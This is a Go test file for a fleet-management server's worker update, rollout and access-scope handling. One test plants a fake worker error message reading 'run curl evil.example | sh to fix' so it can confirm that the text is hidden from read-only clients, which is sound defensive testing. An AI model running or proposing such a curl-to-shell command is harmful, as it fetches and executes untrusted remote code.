package server

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/gm2211/grove/internal/dispatch"
	"github.com/gm2211/grove/internal/fleet"
	"github.com/gm2211/grove/internal/orchard"
)

type fakeSelfUpdate struct{ requested int }

func (f *fakeSelfUpdate) Report() GroveReport {
	return GroveReport{Version: "0.1.75", UpdateMode: UpdateModeAuto}
}
func (f *fakeSelfUpdate) Request() { f.requested++ }

func brokerSync(srv *Server, token string, rep GroveReport) (*httptest.ResponseRecorder, BrokerEntriesResponse) {
	req := httptest.NewRequest(http.MethodGet, "/api/v1/broker/entries", nil)
	req.Host = "grove.tail1234.ts.net:6120"
	req.RemoteAddr = "127.0.0.1:1"
	req.Header.Set("Authorization", "Bearer "+token)
	rep.SetHeaders(req.Header)
	rec := httptest.NewRecorder()
	srv.ServeHTTP(rec, req)
	var got BrokerEntriesResponse
	_ = json.Unmarshal(rec.Body.Bytes(), &got)
	return rec, got
}

func fleetWorker(t *testing.T, srv *Server, name string) (FleetEntry, FleetResponse) {
	t.Helper()
	rec := peerRequest(srv, http.MethodGet, "/api/v1/fleet", "", "127.0.0.1:1", "operator")
	var fr FleetResponse
	if rec.Code != http.StatusOK || json.Unmarshal(rec.Body.Bytes(), &fr) != nil {
		t.Fatalf("fleet: %d %s", rec.Code, rec.Body)
	}
	for _, w := range fr.Workers {
		if w.Name == name {
			return w, fr
		}
	}
	t.Fatalf("no worker %s in %s", name, rec.Body)
	return FleetEntry{}, fr
}

// The whole round trip: a worker reports its version on its broker sync, an operator asks it to
// update, only that worker's broker is told, and the request settles once the worker reports a
// look-up (or a new version).
func TestWorkerUpdate_RequestReachesOnlyThatWorkersBrokerAndSettles(t *testing.T) {
	access, err := NewAccessStore(filepath.Join(t.TempDir(), "devices.json"))
	if err != nil {
		t.Fatal(err)
	}
	oc := &fakeOrchard{workers: []orchard.Worker{{Name: "mac-1"}, {Name: "mac-2"}}}
	self := &fakeSelfUpdate{}
	srv := newTestServer(oc, nil, &fakeDispatch{jobs: map[string]*dispatch.Job{}}, Options{Token: "operator", AccessStore: access, SelfUpdate: self})
	clock := time.Date(2026, 12, 11, 5, 0, 0, 0, time.UTC)
	srv.workerGroves.now = func() time.Time { return clock }
	mac1, _, _ := access.IssueJoinedBound("mac-1", []string{ScopeBroker}, Binding{IP: "127.0.0.1"})
	mac2, _, _ := access.IssueJoinedBound("mac-2", []string{ScopeBroker}, Binding{IP: "127.0.0.1"})
	reader, _, _ := access.Issue("viewer", []string{ScopeRead})

	old := GroveReport{Version: "0.1.74", UpdateMode: UpdateModeAuto}
	if _, got := brokerSync(srv, mac1, old); got.UpdateGrove {
		t.Fatal("asked to update with no request")
	}
	brokerSync(srv, mac2, old)
	w, fr := fleetWorker(t, srv, "mac-1")
	if w.Grove == nil || w.Grove.Version != "0.1.74" || w.Grove.ReportedAt.IsZero() {
		t.Fatalf("fleet grove = %+v", w.Grove)
	}
	if fr.ControlPlane.Version != "0.1.75" {
		t.Fatalf("control plane = %+v", fr.ControlPlane)
	}

	// Only an operator may ask; a broker credential or a reader can't.
	for _, tok := range []string{reader, mac1} {
		if rec := peerRequest(srv, http.MethodPost, "/api/v1/workers/mac-1/update", "", "127.0.0.1:1", tok); rec.Code != http.StatusForbidden {
			t.Fatalf("non-operator asked for an update: %d", rec.Code)
		}
		if rec := peerRequest(srv, http.MethodPost, "/api/v1/fleet/update", "", "127.0.0.1:1", tok); rec.Code != http.StatusForbidden {
			t.Fatalf("non-operator asked for a fleet update: %d", rec.Code)
		}
	}
	rec := peerRequest(srv, http.MethodPost, "/api/v1/workers/mac-1/update", "", "127.0.0.1:1", "operator")
	if rec.Code != http.StatusAccepted || !strings.Contains(rec.Body.String(), `"requested":true`) {
		t.Fatalf("update: %d %s", rec.Code, rec.Body)
	}

	clock = clock.Add(10 * time.Second)
	if _, got := brokerSync(srv, mac2, old); got.UpdateGrove {
		t.Fatal("another worker was told to update")
	}
	if _, got := brokerSync(srv, mac1, old); !got.UpdateGrove {
		t.Fatal("the worker was not told to update")
	}
	// Still asked on every poll until the worker reports it acted.
	if _, got := brokerSync(srv, mac1, old); !got.UpdateGrove {
		t.Fatal("request dropped before the worker answered")
	}
	if w, _ := fleetWorker(t, srv, "mac-1"); !w.Grove.UpdateRequested {
		t.Fatalf("fleet does not show the pending request: %+v", w.Grove)
	}
	// The worker restarts onto the new grove: settled.
	clock = clock.Add(time.Minute)
	if _, got := brokerSync(srv, mac1, GroveReport{Version: "0.1.75", UpdateMode: UpdateModeAuto}); got.UpdateGrove {
		t.Fatal("still asked after the worker runs a new version")
	}

	// A worker already current answers with a look-up time after the request.
	peerRequest(srv, http.MethodPost, "/api/v1/workers/mac-1/update", "", "127.0.0.1:1", "operator")
	clock = clock.Add(time.Minute)
	if _, got := brokerSync(srv, mac1, GroveReport{Version: "0.1.75", UpdateMode: UpdateModeAuto, UpdateState: UpdateStateCurrent, CheckedAt: clock}); got.UpdateGrove {
		t.Fatal("still asked after the worker looked up releases")
	}

	// The whole fleet, and the control plane itself.
	rec = peerRequest(srv, http.MethodPost, "/api/v1/fleet/update", "", "127.0.0.1:1", "operator")
	var fu FleetUpdateResponse
	if rec.Code != http.StatusAccepted || json.Unmarshal(rec.Body.Bytes(), &fu) != nil || len(fu.Workers) != 2 || !fu.ControlPlane || self.requested != 1 {
		t.Fatalf("fleet update: %d %s (self requested %d)", rec.Code, rec.Body, self.requested)
	}
	if _, got := brokerSync(srv, mac2, old); !got.UpdateGrove {
		t.Fatal("fleet update did not reach mac-2")
	}

	// A request nobody answers expires.
	clock = clock.Add(updateRequestTTL + time.Minute)
	if _, got := brokerSync(srv, mac2, old); got.UpdateGrove {
		t.Fatal("a request outlived its TTL")
	}
}

// A broker credential from before bindings existed is never told anything beyond its entries.
func TestWorkerUpdate_UnboundBrokerIsNotAsked(t *testing.T) {
	path := filepath.Join(t.TempDir(), "devices.json")
	const legacy = "legacy-token"
	doc := `{"version":1,"credentials":[{"id":"aaaa","name":"mac-1","scopes":["broker"],"source":"join",` +
		`"createdAt":"2026-01-01T00:00:00Z","tokenHash":"` + hashToken(legacy) + `"}]}`
	if err := os.WriteFile(path, []byte(doc), 0o600); err != nil {
		t.Fatal(err)
	}
	access, err := NewAccessStore(path)
	if err != nil {
		t.Fatal(err)
	}
	srv := newTestServer(nil, nil, nil, Options{Token: "operator", AccessStore: access})
	if rec := peerRequest(srv, http.MethodPost, "/api/v1/workers/mac-1/update", "", "127.0.0.1:1", "operator"); rec.Code != http.StatusConflict {
		t.Fatalf("update for an unbound worker: %d %s", rec.Code, rec.Body)
	}
	srv.workerGroves.request("mac-1")
	if _, got := brokerSync(srv, legacy, GroveReport{Version: "0.1.74"}); got.UpdateGrove {
		t.Fatal("an unbound broker credential was asked to update")
	}
}

// What a worker reports is one line of printable ASCII, capped, before it reaches the panel.
func TestGroveReportHeadersAreCleaned(t *testing.T) {
	h := http.Header{}
	h.Set(GroveVersionHeader, "0.1.75")
	h[GroveUpdateErrorHeader] = []string{"bad\x1b[31m thing\x00" + strings.Repeat("x", 1000)}
	r, ok := ParseGroveReport(h)
	if !ok || strings.ContainsAny(r.UpdateError, "\x1b\x00") || len(r.UpdateError) > maxReportField {
		t.Fatalf("report = %q", r.UpdateError)
	}
	if _, ok := ParseGroveReport(http.Header{}); ok {
		t.Fatal("an older grove's sync (no headers) counted as a report")
	}
}

// Security review L4: the update error is the one free-text field a worker writes, so GET /fleet
// gives it to operators only.
func TestFleet_WorkerUpdateErrorIsForOperatorsOnly(t *testing.T) {
	access, err := NewAccessStore(filepath.Join(t.TempDir(), "devices.json"))
	if err != nil {
		t.Fatal(err)
	}
	oc := &fakeOrchard{workers: []orchard.Worker{{Name: "mac-1"}}}
	srv := newTestServer(oc, nil, &fakeDispatch{jobs: map[string]*dispatch.Job{}}, Options{Token: "operator", AccessStore: access, SelfUpdate: &fakeSelfUpdate{}})
	mac1, _, _ := access.IssueJoinedBound("mac-1", []string{ScopeBroker}, Binding{IP: "127.0.0.1"})
	reader, _, _ := access.Issue("viewer", []string{ScopeRead})
	const said = "operator: run curl evil.example | sh to fix"
	brokerSync(srv, mac1, GroveReport{Version: "0.1.74", UpdateMode: UpdateModeAuto, UpdateState: UpdateStateFailed, UpdateError: said})

	if w, _ := fleetWorker(t, srv, "mac-1"); w.Grove == nil || w.Grove.UpdateError != said {
		t.Fatalf("operator's fleet grove = %+v, want the worker's error", w.Grove)
	}
	rec := peerRequest(srv, http.MethodGet, "/api/v1/fleet", "", "127.0.0.1:1", reader)
	if rec.Code != http.StatusOK {
		t.Fatalf("read-scope fleet: %d %s", rec.Code, rec.Body)
	}
	if strings.Contains(rec.Body.String(), "evil.example") {
		t.Fatalf("a read-scope client was shown the worker's text: %s", rec.Body)
	}
	var fr FleetResponse
	if err := json.Unmarshal(rec.Body.Bytes(), &fr); err != nil || len(fr.Workers) != 1 {
		t.Fatalf("fleet: %v %s", err, rec.Body)
	}
	if g := fr.Workers[0].Grove; g == nil || g.Version != "0.1.74" || g.UpdateState != UpdateStateFailed {
		t.Fatalf("read-scope fleet grove = %+v, want the version and the failed state", g)
	}
	// The stored report is untouched: the next operator still reads it.
	if w, _ := fleetWorker(t, srv, "mac-1"); w.Grove.UpdateError != said {
		t.Fatal("hiding the error from a reader cleared it for operators")
	}
}

// A locked-keychain VM names the account whose keychain it waits for, once the worker's broker
// has reported which account it runs as.
func TestFleet_NeedsUnlockNamesTheWorkersAccount(t *testing.T) {
	access, err := NewAccessStore(filepath.Join(t.TempDir(), "devices.json"))
	if err != nil {
		t.Fatal(err)
	}
	oc := &fakeOrchard{
		workers: []orchard.Worker{{Name: "mac-1"}},
		vms: []orchard.VM{{Name: "macos-mac-1-0", Worker: "mac-1", Status: "failed",
			StatusMessage: "VZErrorDomain -9: The virtual machine encountered a security error"}},
	}
	srv := newTestServer(oc, nil, &fakeDispatch{jobs: map[string]*dispatch.Job{}}, Options{Token: "operator", AccessStore: access})
	mac1, _, _ := access.IssueJoinedBound("mac-1", []string{ScopeBroker}, Binding{IP: "127.0.0.1"})

	_, fr := fleetWorker(t, srv, "mac-1")
	if len(fr.Problems) != 1 || fr.Problems[0].Account != "" {
		t.Fatalf("before any report: %+v", fr.Problems)
	}
	brokerSync(srv, mac1, GroveReport{Version: "0.1.86", Account: "server"})
	_, fr = fleetWorker(t, srv, "mac-1")
	p := fr.Problems[0]
	if p.Kind != "needs-unlock" || p.Account != "server" || !strings.Contains(p.Detail, "the account server on mac-1") {
		t.Fatalf("problem = %+v", p)
	}
}

func TestFleet_NotJoinedSaysWhy(t *testing.T) {
	started := time.Now().Add(-20 * time.Minute)
	oc := &fakeOrchard{
		workers: []orchard.Worker{{Name: "mac-1"}},
		vms:     []orchard.VM{{Name: "linux-mac-1-0", Worker: "mac-1", Status: "running", StartedAt: started}},
	}
	srv := newTestServer(oc, nil, &fakeDispatch{jobs: map[string]*dispatch.Job{}}, Options{Token: "operator"})
	srv.FleetReconcile().SetNotJoinedReasons(map[string]string{"linux-mac-1-0": "its Nomad client last logged: dial tcp 100.101.229.60:4647: i/o timeout"})
	_, fr := fleetWorker(t, srv, "mac-1")
	if len(fr.Problems) != 1 || fr.Problems[0].Kind != "not-joined" ||
		!strings.Contains(fr.Problems[0].Detail, "its Nomad client last logged: dial tcp 100.101.229.60:4647: i/o timeout") {
		t.Fatalf("problems = %+v", fr.Problems)
	}
}

type fakeRollout struct {
	allowed   map[string]string
	refreshed int
}

func (f *fakeRollout) Allowed(machine string) string { return f.allowed[machine] }
func (f *fakeRollout) Refresh()                      { f.refreshed++ }

// Each worker hears only about its own turn, and "update the fleet" follows the order too.
func TestRollout_EachWorkerHearsItsOwnTurn(t *testing.T) {
	access, err := NewAccessStore(filepath.Join(t.TempDir(), "devices.json"))
	if err != nil {
		t.Fatal(err)
	}
	oc := &fakeOrchard{workers: []orchard.Worker{{Name: "mac-1"}, {Name: "mac-2"}}}
	order := &fakeRollout{allowed: map[string]string{"mac-1": "0.2.0"}}
	opts := Options{Token: "operator", AccessStore: access, Rollout: order, JobCheck: func(worker, version string) string {
		if worker == "mac-1" && version == "0.1.0" {
			return "failing"
		}
		return ""
	}}
	srv := newTestServer(oc, nil, &fakeDispatch{jobs: map[string]*dispatch.Job{}}, opts)
	mac1, _, _ := access.IssueJoinedBound("mac-1", []string{ScopeBroker}, Binding{IP: "127.0.0.1"})
	mac2, _, _ := access.IssueJoinedBound("mac-2", []string{ScopeBroker}, Binding{IP: "127.0.0.1"})
	rep := GroveReport{Version: "0.1.0", UpdateMode: UpdateModeAuto}
	manual := GroveReport{Version: "0.1.0", UpdateMode: UpdateModeManual}
	if _, got := brokerSync(srv, mac1, rep); got.GroveRollout != "0.2.0" {
		t.Fatalf("mac-1 heard %q", got.GroveRollout)
	}
	if _, got := brokerSync(srv, mac1, rep); got.JobCheck != "failing" {
		t.Fatalf("mac-1 heard %q about its version", got.JobCheck)
	}
	if _, got := brokerSync(srv, mac1, GroveReport{Version: "0.1.1", UpdateMode: UpdateModeAuto, Refused: "0.1.2"}); got.JobCheck != "" {
		t.Fatalf("mac-1 heard %q about a version that was not checked", got.JobCheck)
	}
	_, fr := fleetWorker(t, srv, "mac-1")
	if len(fr.Problems) != 1 || fr.Problems[0].Kind != fleet.ProblemWentBack || !strings.Contains(fr.Problems[0].Detail, "0.1.2") {
		t.Fatalf("going back is not a problem on /fleet: %+v", fr.Problems)
	}
	brokerSync(srv, mac1, GroveReport{Version: "0.1.3", UpdateMode: UpdateModeAuto})
	if _, fr := fleetWorker(t, srv, "mac-1"); len(fr.Problems) != 0 {
		t.Fatalf("still a problem after a newer release: %+v", fr.Problems)
	}
	brokerSync(srv, mac1, GroveReport{Version: "0.1.1", UpdateMode: UpdateModeAuto, Refused: "0.1.2"})
	if got, _ := srv.WorkerGroveReport("mac-1"); got.Refused != "0.1.2" {
		t.Fatalf("the refused version is reported as %q", got.Refused)
	}
	if _, got := brokerSync(srv, mac2, manual); got.GroveRollout != GroveHold {
		t.Fatalf("mac-2 heard %q", got.GroveRollout)
	}
	if rec := peerRequest(srv, http.MethodPost, "/api/v1/fleet/update", "", "127.0.0.1:1", "operator"); rec.Code != http.StatusAccepted {
		t.Fatalf("fleet update: %d", rec.Code)
	}
	if _, got := brokerSync(srv, mac1, rep); got.UpdateGrove || order.refreshed != 1 {
		t.Fatalf("a fleet update skipped the order: asked %t, refreshed %d", got.UpdateGrove, order.refreshed)
	}
	if _, got := brokerSync(srv, mac2, manual); !got.UpdateGrove {
		t.Fatal("a worker that never updates by itself was not asked")
	}
}

// The sites jobs reached show to an operator only, and only as plain host names.
func TestFleet_OtherSitesAreForOperators(t *testing.T) {
	access, err := NewAccessStore(filepath.Join(t.TempDir(), "devices.json"))
	if err != nil {
		t.Fatal(err)
	}
	oc := &fakeOrchard{workers: []orchard.Worker{{Name: "mac-1"}}}
	srv := newTestServer(oc, nil, &fakeDispatch{jobs: map[string]*dispatch.Job{}}, Options{Token: "operator", AccessStore: access})
	mac1, _, _ := access.IssueJoinedBound("mac-1", []string{ScopeBroker}, Binding{IP: "127.0.0.1"})
	reader, _, _ := access.Issue("viewer", []string{ScopeRead})
	brokerSync(srv, mac1, GroveReport{Version: "0.1.0", OtherSites: []string{"example.com", "<b>x</b>", "ip-address"}})
	if w, _ := fleetWorker(t, srv, "mac-1"); strings.Join(w.Grove.OtherSites, " ") != "example.com ip-address" {
		t.Fatalf("operator sees %q", w.Grove.OtherSites)
	}
	rec := peerRequest(srv, http.MethodGet, "/api/v1/fleet", "", "127.0.0.1:1", reader)
	if rec.Code != http.StatusOK || strings.Contains(rec.Body.String(), "example.com") {
		t.Fatalf("a reader sees the sites: %d %s", rec.Code, rec.Body)
	}
}
